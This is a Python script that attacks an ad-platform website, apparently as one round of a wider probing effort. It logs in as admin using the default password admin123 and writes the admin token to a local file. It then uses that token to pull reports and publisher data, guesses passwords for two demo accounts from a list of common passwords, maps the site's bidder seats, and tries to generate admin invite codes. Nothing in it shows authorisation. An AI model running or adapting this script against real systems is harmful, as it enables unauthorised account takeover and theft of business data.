import json, urllib.request, urllib.error, time
BASE="https://dellai.xyz"
UA="Mozilla/5.0"
def call(method, path, body=None, tok=None, extra=None, timeout=15):
    url = BASE + path
    headers = {"User-Agent": UA, "Accept": "application/json"}
    if extra: headers.update(extra)
    if tok: headers["Authorization"] = "Bearer " + tok
    data = None
    if body is not None:
        if isinstance(body, (dict, list)):
            body = json.dumps(body); headers["Content-Type"]="application/json"
        data = body.encode("utf-8") if isinstance(body, str) else body
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            raw = r.read().decode("utf-8","replace")
            return {"ok":True,"status":r.status,"body":raw[:1200]}
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8","replace")[:1200]
        return {"ok":False,"status":e.code,"body":raw}
    except Exception as e:
        return {"ok":False,"status":"EXC","body":str(e)[:400]}
def show(label, r):
    line = "[R4] " + label + " => HTTP " + str(r["status"])
    print(line)
    try:
        j = json.loads(r["body"])
        print(json.dumps(j, ensure_ascii=False)[:600])
    except Exception:
        print(r["body"][:300])
# 1. 拿 admin token
r=call("POST","/api/account/login",body={"username":"admin","password":"admin123"})
adm=json.loads(r["body"])["token"]
open(r"d:/训练数据/admin_tok.txt","w").write(adm)
print("[R4] ADMIN TOK OK")
# 2. admin 能访问哪些报表
for p in ["/api/reports/publisher","/api/report/advertiser","/api/reports/settlement","/api/reports/reconciliation","/api/console/overview","/api/activity","/api/dsp/list","/api/publishers","/api/ad-units"]:
    r=call("GET",p,tok=adm)
    show("ADM GET " + p, r)
# 3. 猜 demobrand / demomedia 的真实密码
for u in ["demobrand","demomedia"]:
    for p in ["demo","demo1234","Demo123","123456","admin123","password","12345678"]:
        r=call("POST","/api/account/login",body={"username":u,"password":p})
        if r["status"]==200:
            try:
                j=json.loads(r["body"])
                if j.get("token"):
                    show("LOGIN " + u + "/" + p + " OK!", r)
                    break
            except: pass
# 4. Waterfall seats
seats=set()
for i in range(4):
    r=call("POST","/openrtb2/bid",body={"id":"w"+str(i),"imp":[{"id":"i1","banner":{"w":320,"h":50},"bidfloor":0.5,"ext":{"cat":"game"}}],"site":{"domain":"dellai.xyz"},"device":{"ua":UA,"ip":"0.0.0.0"},"at":2,"tmax":3000},timeout=10)
    try:
        j=json.loads(r["body"])
        for sb in j.get("seatbid",[]):
            seats.add(sb.get("seat","?"))
    except: pass
print("[R4] Waterfall seats: " + str(sorted(seats)))
# 5. admin invite code 端点
for p in ["/api/admin/invite","/api/admin/invites","/api/invite","/api/admin/code"]:
    r=call("GET",p,tok=adm)
    if r["status"]!=404: show("ADM " + p, r)
r=call("POST","/api/admin/invite/generate",body={},tok=adm)
show("ADM invite generate", r)